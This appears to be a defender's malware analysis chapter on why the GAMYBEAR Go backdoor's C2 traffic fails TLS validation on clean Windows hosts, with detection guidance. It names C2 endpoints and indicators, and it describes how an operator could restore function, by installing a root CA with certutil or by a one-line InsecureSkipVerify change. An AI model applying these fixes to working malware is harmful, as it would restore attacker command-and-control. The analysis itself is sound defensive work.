# 06 — The TLS failure: why GAMYBEAR is broken in clean environments

This is the single most consequential finding in the analysis and the one most likely to be operationally useful for defenders. It is also the finding that frames our publication narrative: GAMYBEAR is a piece of state-aligned APT tooling that, due to a single design oversight, does not work in default-configured Windows environments.

## The mechanism

GAMYBEAR uses `net/http.DefaultClient` exclusively. Every HTTP interaction — the `POST /register` call in `main.register`, the `GET /c2/get_commands/<UUID>` polls in `main.listener`, the `POST /c2/command_out/<UUID>` calls in `main.sender` — goes through this single shared client.

`net/http.DefaultClient` is constructed with no `Transport` override. It inherits `net/http.DefaultTransport`, which is constructed with no `TLSClientConfig` override. Inheriting Go's defaults:

```go
&tls.Config{
    // All fields zero-valued
}
```

A zero-valued `tls.Config` produces a TLS client that:
- Performs full certificate chain validation against the system trust store
- Has `InsecureSkipVerify == false`
- Has `RootCAs == nil`, falling back to `crypto/x509.SystemCertPool()`
- Has `VerifyPeerCertificate == nil`, no custom verification hook
- Requires a hostname match against the certificate's Subject Alternative Name (SAN) extension

When this client dials `https://185.223.93.102`, the C2 presents its self-signed certificate (`CN=cloudflare-dns.com, O=Company Ltd, L=Moscow, ST=Moscow, C=RU`). Go's TLS stack then performs:

1. **Chain construction**: walk the chain from the leaf to a trusted root. The certificate is self-signed, so the chain has length 1 and the only root candidate is the leaf itself.
2. **Trust pool lookup**: check whether this self-signed certificate is present in `SystemCertPool()`. On a default Windows install, the Windows trust store does not contain this certificate. The lookup returns nothing.
3. **Error path**: `crypto/x509.UnknownAuthorityError` is constructed and returned up the call stack.
4. **Alert**: the TLS state machine emits `Alert(level=fatal, description=bad_certificate=42)` to the server and tears down the connection.

The `http.DefaultClient.Get` / `.Post` call returns an error of the form:

```
Get "https://185.223.93.102/c2/get_commands/...": tls: failed to verify certificate:
x509: certificate signed by unknown authority
```

In `main.listener`, this error is caught:

```go
if err != nil {
    log.Println(err)
    time.Sleep(5 * time.Second)
    continue
}
```

The bot loops indefinitely, never advancing past the GET stage.

In `main.register`, the same error occurs but is silently absorbed:

```go
resp, err := http.DefaultClient.Post(url+"/register", "application/json", ...)
// err is discarded; resp is nil
defer resp.Body.Close()  // <- nil pointer dereference avoided by Go's deferred eval; but res.Body fails
```

In our reconstruction, this means the bot **completes the `register` flow** (writes the persistence file successfully) but **never actually delivers the registration beacon to the C2**. This matches what we observed during detonation: `%APPDATA%\updater.json` was written, but FakeNet observed no registration POST traffic at all.

## How would the operator make this work?

For GAMYBEAR to function in a deployed environment, ONE of the following must be true:

1. **The operator's CA is installed into the Windows root trust store before GAMYBEAR runs.**
   - This requires a separate pre-installation step (likely in `updater.ps1`).
   - The cert install is itself a detectable artifact (registry write to `HKLM\SOFTWARE\Microsoft\SystemCertificates\Root\Certificates` or HKCU equivalent).
   - CERT-UA's writeup does not document such a step. Either CERT-UA missed it, or the upstream stage uses a different mechanism.

2. **The bot is modified to set `InsecureSkipVerify: true`.**
   - Trivial code change: `Transport: &http.Transport{TLSClientConfig: &tls.Config{InsecureSkipVerify: true}}`.
   - **Not present** in this binary; the sender uses `http.DefaultClient` exclusively.
   - Variants may differ; recommend checking `ieupdater.exe` for this.

3. **The C2 obtains a valid Let's Encrypt cert.**
   - Would require a public DNS name pointed at the C2 IP; CERT-UA documents `grizzlyconnect.net` as related infrastructure but the analyzed sample targets a bare IP.
   - **Not observed** in the analyzed C2 setup.

4. **The bot uses cert pinning bypassing system trust.**
   - Would require a `VerifyPeerCertificate` callback comparing against a known cert hash.
   - **Not present** in this binary (no `VerifyPeerCertificate` reference, no embedded cert blobs in `.rdata` other than the standard Go bundled root CAs in `crypto/x509/root_windows.go`).

The most likely real-world scenario is option 1: `updater.ps1` performs a `certutil -addstore Root <ca.cer>` invocation or a direct registry write. We have not analyzed `updater.ps1` here, so this is a hypothesis pending verification.

## Why this is a major OPSEC failure

This is not a subtle bug; it is the kind of error an operator would catch within five minutes of running the bot against a non-controlled test environment. Two possibilities:

**Possibility A**: the operator only ever tests GAMYBEAR on hosts where they have pre-staged the operator CA. The bot "works" in their development environment because their development environment is unrepresentative.

**Possibility B**: the operator relies on the `updater.ps1` dropper to install the cert before GAMYBEAR runs, and considers this a feature (the bot is inert without the dropper's stage-setting). The pre-deployment of the CA, in this view, is a deliberate part of the kill chain rather than a bug.

Both possibilities point to the same operational reality: **GAMYBEAR has a critical dependency on an upstream stage that defenders should target for detection**. Whether that upstream stage is `updater.ps1` performing a `certutil` invocation, or a separate dropper performing direct registry writes to `SystemCertificates\Root`, the cert-install step is high-signal and worth monitoring.

## Detection consequences

Three detection opportunities arise from this finding:

### 1. The TLS failure pattern itself

A clean Windows host running GAMYBEAR (without operator CA) produces a periodic TLS handshake failure pattern:

- Every 5 seconds (after the listener's error path fires)
- Targeting the same C2 IP
- With the same Go-default Client Hello (JA3 `397c55c9aaf9820f7655666ee7fc3c2d`)
- Followed by `Alert(bad_certificate=42)` from the client

This is detectable in TLS metadata pipelines (Zeek `ssl.log` with `validation_status` field, Suricata `tls.log` with `tls.alert_description`, NSM tools that record TLS handshake outcomes). See [`suricata/gamybear.rules`](../suricata/gamybear.rules) rules 9000005 and 9000006.

### 2. The CA install step (upstream)

If `updater.ps1` performs CA installation, the registry-write event is detectable on hosts running Sysmon Event ID 12/13/14:

```
TargetObject: HKLM\SOFTWARE\Microsoft\SystemCertificates\Root\Certificates\<thumbprint>\Blob
EventType: SetValue
Image: powershell.exe
```

Or via the `certutil -addstore` command line, visible in Sysmon Event ID 1.

### 3. The persistence file (downstream evidence)

The bot writes `%APPDATA%\updater.json` on first run regardless of whether the registration POST succeeds. This file's existence is high-fidelity evidence that GAMYBEAR has executed at least once. See `docs/07-persistence-correction.md`.

## Variant comparison opportunity

The `ieupdater.exe` variant (CERT-UA-cited SHA-256 `5d3f5d174369b34c436df0ad467236bd477b12b817768e19113969e08d74ef5d`) was not analyzed in this repository, but the question of whether the operator has *fixed* this issue in subsequent builds is significant. Comparison points:

- Does `ieupdater.exe` still use `http.DefaultClient`?
- Or has the operator switched to a custom transport with `InsecureSkipVerify` or a pinned root?
- If pinned, the embedded cert / pubkey hash would be visible in `.rdata`.

If the variant has been fixed, the analyzed sample represents an earlier development iteration; if not, the operator has continued shipping broken malware for at least the documented Nov 2025 campaign window.

## Bottom line

GAMYBEAR's reliance on `http.DefaultClient` is the equivalent of a malware author shipping a binary that requires network admin to first run `setx PATH ...` on every target host. The bot can be made to work via external preparation, but it is observably non-functional in any environment that does not receive that preparation. This is a meaningful defensive asymmetry: defenders can rely on the bot's own failure mode as a signal, can target the upstream cert-install step as a high-confidence indicator, and can detect successful operations only on hosts where the cert-install signal has fired.
